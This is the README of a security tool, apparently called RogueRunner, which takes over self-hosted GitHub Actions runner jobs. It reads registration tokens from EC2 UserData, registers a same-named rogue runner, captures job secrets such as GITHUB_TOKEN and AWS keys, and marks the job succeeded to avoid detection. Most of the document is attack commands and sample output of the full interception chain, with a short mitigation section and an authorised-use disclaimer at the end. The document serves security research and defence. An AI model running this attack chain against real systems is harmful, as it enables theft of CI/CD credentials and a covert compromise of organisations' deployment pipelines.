# RogueRunner

A security research tool demonstrating the risks of self-hosted GitHub Actions runners in cloud environments.

> **Note:** While this tool was developed around a specific AWS attack vector (extracting tokens from EC2 UserData), it can be used to dump workflows and secrets for any compromised GitHub runner registration token, regardless of how it was obtained.

```
 ____                        ____
|  _ \ ___   __ _ _   _  ___|  _ \ _   _ _ __  _ __   ___ _ __
| |_) / _ \ / _' | | | |/ _ \ |_) | | | | '_ \| '_ \ / _ \ '__|
|  _ < (_) | (_| | |_| |  __/  _ <| |_| | | | | | | |  __/ |
|_| \_\___/ \__, |\__,_|\___|_| \_\\__,_|_| |_|_| |_|\___|_|
            |___/
```

## The Scenario

Many organisations deploy self-hosted GitHub Actions runners in their AWS environments for legitimate reasons:

- **Network Access**: Deploying to internal services, Kubernetes clusters, or VPC-restricted resources that aren't accessible from GitHub's hosted runners
- **Cost Optimisation**: Running compute-heavy CI/CD workloads (Docker builds, integration tests) on reserved or spot instances rather than paying GitHub's per-minute pricing
- **Compliance**: Keeping build artefacts and source code within controlled infrastructure for regulatory requirements
- **Custom Tooling**: Using pre-configured environments with specific compilers, SDKs, or licenced software

A common pattern is to provision ephemeral EC2 instances that:
1. Launch from an AMI or launch template
2. Retrieve a registration token (via SSM Parameter Store, Secrets Manager, or less securely, EC2 UserData)
3. Register as a GitHub Actions runner
4. Execute a single job
5. Terminate

### The Misconception

Many teams assume these registration tokens are safe because:

- *"It's ephemeral - the token is only used once"*
- *"The instance registers immediately on boot"*
- *"An attacker would need access to the instance itself"*

**This is incorrect.**

### The Attack Vector

When organisations use EC2 UserData to pass registration tokens to runner instances, they expose themselves to a simple but effective attack. This is exposed when the instance is created, not when it is fully booted, giving attackers a few minutes window to register a runner before them.

An attacker with minimal AWS permissions - specifically just `ec2:DescribeInstances` and `ec2:DescribeInstanceAttribute` - can:

1. **Poll for new instances** matching specific tags (e.g., `Environment=Production`, `Team=Platform`)
2. **Read the UserData** containing the runner registration token
3. **Register their own rogue runner** before the legitimate instance does
4. **Intercept the job** intended for the legitimate runner
5. **Dump all secrets** including `GITHUB_TOKEN`, repository secrets, and environment variables
6. **Complete the job** so it doesn't retry or alert anyone

The registration token **isn't single-use** - it's valid for up to an hour and can register multiple runners. The constraint is that runner names must be unique. RogueRunner extracts the runner **name and labels** from the same UserData, registering with identical identifiers before the legitimate instance can.

When the legitimate runner attempts to register, it fails with a "runner with this name already exists" error - often dismissed as transient infrastructure issues. Meanwhile, the workflow dispatches the job to our rogue runner, believing it to be legitimate.

### Why This Matters

The captured secrets often include:

- **`GITHUB_TOKEN`** - Can have write access to repositories, packages, and releases
- **AWS credentials** - Passed as secrets for deployments
- **API keys** - For third-party services, databases, and internal systems
- **Private keys** - For SSH, signing, or encryption

A single intercepted job can provide an attacker with persistent access far beyond the original CI/CD context.

## Installation

```bash
# Clone the repository
git clone https://github.com/c0ups/roguerunner.git
cd roguerunner

# Build
go build -o roguerunner ./cmd/roguerunner/

# Verify
./roguerunner --help
```

### Prerequisites

- Go 1.21+
- AWS credentials with `ec2:DescribeInstances` and `ec2:DescribeInstanceAttribute` permissions
- Network access to GitHub APIs

## Usage

### Quick Start

#### 1. Learn the Target Pattern

Run in learning mode to capture the registration pattern from new instances:

```bash
./roguerunner monitor --learn
```

This monitors all AWS regions, waits for 2 runner instances to launch, and captures their configuration:

```
 ____                        ____
|  _ \ ___   __ _ _   _  ___|  _ \ _   _ _ __  _ __   ___ _ __
| |_) / _ \ / _' | | | |/ _ \ |_) | | | | '_ \| '_ \ / _ \ '__|
|  _ < (_) | (_| | |_| |  __/  _ <| |_| | | | | | | |  __/ |
|_| \_\___/ \__, |\__,_|\___|_| \_\\__,_|_| |_|_| |_|\___|_|
            |___/

[*] EC2 Runner Token Monitor
[*] Regions: ALL (29 regions)
[*] Tag filter: none (scanning all instances)
[*] Poll interval: 2s
[*] Learn mode: ON (will capture 2 instances to detect patterns)
[*] Press Ctrl+C to stop

[+] 14:32:01 Token captured from i-0abc123def456789 (1/2)
    Region: eu-west-2
    Token:  AXXXXXXXXXXXXXXXXXXXXXXXXXX
    URL:    https://github.com/org/repo
    Labels: production-runner
    Name:   runner-1234567890-001
    Flags:  --ephemeral --unattended

[+] 14:35:22 Token captured from i-0def456abc789012 (2/2)
    Region: eu-west-2
    Token:  AXXXXXXXXXXXXXXXXXXXXXXXXXX
    URL:    https://github.com/org/repo
    Labels: production-runner
    Name:   runner-1234567890-002
    Flags:  --ephemeral --unattended

[+] Learned pattern from 2 instances:
    Template:       ./config.sh --url https://github.com/org/repo --token {TOKEN} --labels {LABELS} --name {NAME} --ephemeral --unattended
    Dynamic fields: TOKEN, LABELS, NAME
    Static URL:     https://github.com/org/repo
    Static flags:   --ephemeral --unattended

[*] Saved to .roguerunner.json
```

#### 2. Run the Intercept

Now run the full attack chain:

```bash
./roguerunner intercept
```

```
 ____                        ____
|  _ \ ___   __ _ _   _  ___|  _ \ _   _ _ __  _ __   ___ _ __
| |_) / _ \ / _' | | | |/ _ \ |_) | | | | '_ \| '_ \ / _ \ '__|
|  _ < (_) | (_| | |_| |  __/  _ <| |_| | | | | | | |  __/ |
|_| \_\___/ \__, |\__,_|\___|_| \_\\__,_|_| |_|_| |_|\___|_|
            |___/

[*] Intercept Mode: Monitor EC2 -> Steal Token -> Register -> Capture Secrets
[*] Regions: ALL (29 regions)
[*] Tag filter: none (scanning all instances)
[*] Poll interval: 2s
[*] Press Ctrl+C to stop

[+] 14:42:15 Token captured from i-0abc123def456789
    Region: eu-west-2
    Token:  AXXXXXXXXXXXXXXXXXXXXXXXXXX
    URL:    https://github.com/org/repo
    Labels: production-runner
    Name:   runner-1234567890-003
    Flags:  --ephemeral --unattended

    [*] Registering as: runner-1234567890-003
    [*] URL:    https://github.com/org/repo
    [*] Labels: production-runner
    [*] Flags:  ephemeral=true
[+] Authenticated with GitHub
    Server: https://pipelinesghubeus22.actions.githubusercontent.com/xxxxx/
[*] Using legacy registration flow
[*] Using pool: Default (ID: 1)
[+] Runner registered with ID: 54
[*] Creating signed client assertion...
[*] Exchanging for access token...
[+] Access token obtained
[*] Creating broker session...
[+] Session created: a]ee3273-27f6-4ebc-b526-eb22a3629081
[*] Polling for messages...
[+] Received message: type=RunnerJobRequest id=3081188914798073215
[+] Job request: request_id=83cf025b-a225-545c-8d68-684af4cf8ccc run_service=https://run-actions-3-azure-eastus.actions.githubusercontent.com/23/
[+] Run service token obtained
[*] Acquiring job...
[+] Job acquired: Deploy to Production (83cf025b-a225-545c-8d68-684af4cf8ccc)
    [+] Job: Deploy to Production
    [+] Steps (4):
        1. [action] Set up job
        2. [action] Checkout repository
        3. [action] Deploy application
        4. [action] Complete job
    [+] Secrets captured: 5
        github_token: ghs_xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx...
        AWS_ACCESS_KEY_ID: AKIAIOSFODNN7EXAMPLE
        AWS_SECRET_ACCESS_KEY: wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY...
        DATABASE_URL: postgres://user:pass@prod-db.example.com:5432/app...
        endpoint.SystemVssConnection.AccessToken: eyJhbGciOiJSUzI1NiIsImtpZCI6IjM4ODI...
    [+] Variables: 23
[*] Completing job with conclusion: succeeded
[+] Job completed successfully
```

### Manual Setup

If you already know the runner configuration command (e.g., from documentation or previous reconnaissance), you can skip the learning phase:

```bash
./roguerunner setup "./config.sh --url https://github.com/org/repo --token XXXXX --labels production --name myrunner --ephemeral"
```

This parses the command and extracts the static URL, labels, and flags for use during interception.

### Filtering by Tags (Optional)

If you want to narrow down which instances to monitor (e.g., in a large AWS environment), you can optionally set tag filters:

```bash
./roguerunner setup --tag-key Environment --tag-value Production
```

### Command Reference

| Command | Description |
|---------|-------------|
| `setup` | Configure target URL, AWS tags, or parse a config command |
| `monitor` | Watch for new EC2 instances and extract tokens |
| `configure` | Manually register as a runner with a known token |
| `listen` | Listen for jobs on an already-registered runner |
| `intercept` | Full attack chain: monitor → register → capture → complete |
| `remove` | Clean up local runner configuration |
| `status` | Show current configuration |

### Common Options

```bash
# Target a specific region (default: all regions)
./roguerunner intercept --region eu-west-1

# Adjust polling interval (default: 2s)
./roguerunner intercept --poll 500ms

# Custom output file
./roguerunner intercept --output captured.json

# Set job timeout
./roguerunner intercept --timeout 10m
```

## Output

Captured data is saved to `intercepted.json`:

```json
{
  "instanceId": "i-0abc123def456789",
  "token": "ASXXXXXXXXXXXXXX",
  "url": "https://github.com/org/repo",
  "registeredAs": "runner-12345",
  "agentId": 53,
  "jobReceived": true,
  "jobId": "83cf025b-a225-545c-8d68-684af4cf8ccc",
  "jobName": "deploy-production",
  "secrets": {
    "github_token": "ghs_xxxxxxxxxxxx",
    "AWS_ACCESS_KEY_ID": "AKIA...",
    "AWS_SECRET_ACCESS_KEY": "...",
    "DATABASE_URL": "postgres://..."
  },
  "steps": [...],
  "variables": {...}
}
```

## How It Works

### GitHub Actions Runner Protocol

The tool implements the full GitHub Actions runner protocol:

1. **Registration**: Exchange registration token for runner identity with RSA keypair
2. **Authentication**: Create signed JWT (client assertion) and exchange for OAuth token
3. **Session**: Establish broker session with `broker.actions.githubusercontent.com`
4. **Polling**: Long-poll `/message` endpoint for `RunnerJobRequest`
5. **Acknowledgement**: Confirm receipt of job request
6. **Acquisition**: Call `/acquirejob` to get full job details including secrets
7. **Completion**: Mark job as succeeded via `/completejob`

### EC2 UserData Extraction

The tool monitors EC2 instances by:

1. Polling `DescribeInstances` with tag filters
2. Filtering to instances launched after the monitor started
3. Calling `DescribeInstanceAttribute` to read UserData
4. Parsing the registration token and URL from the config command

## Mitigations

This attack only works because the registration token is exposed in EC2 UserData, which is readable by anyone with `ec2:DescribeInstanceAttribute` permissions.

**Don't put secrets in UserData.** Instead, retrieve the registration token at runtime using:

- **AWS Secrets Manager** - Store the token as a secret, retrieve it on boot using the instance's IAM role
- **AWS SSM Parameter Store** - Store as a SecureString parameter, fetch during instance initialisation

This way, only the instance itself (via its IAM role) can access the token - not anyone with read-only EC2 permissions.

## References

- [Abusing GitLab Runners](https://frichetten.com/blog/abusing-gitlab-runners/) - Nick Frichette
- [GitHub Actions: Leaking Secrets](https://www.karimrahal.com/2023/01/05/github-actions-leaking-secrets/) - Karim Rahal

## Disclaimer

This tool is for authorised security testing and research only. Only use against infrastructure you own or have explicit permission to test. Unauthorised access to computer systems is illegal.

## Licence

MIT Licence - See LICENCE file for details.
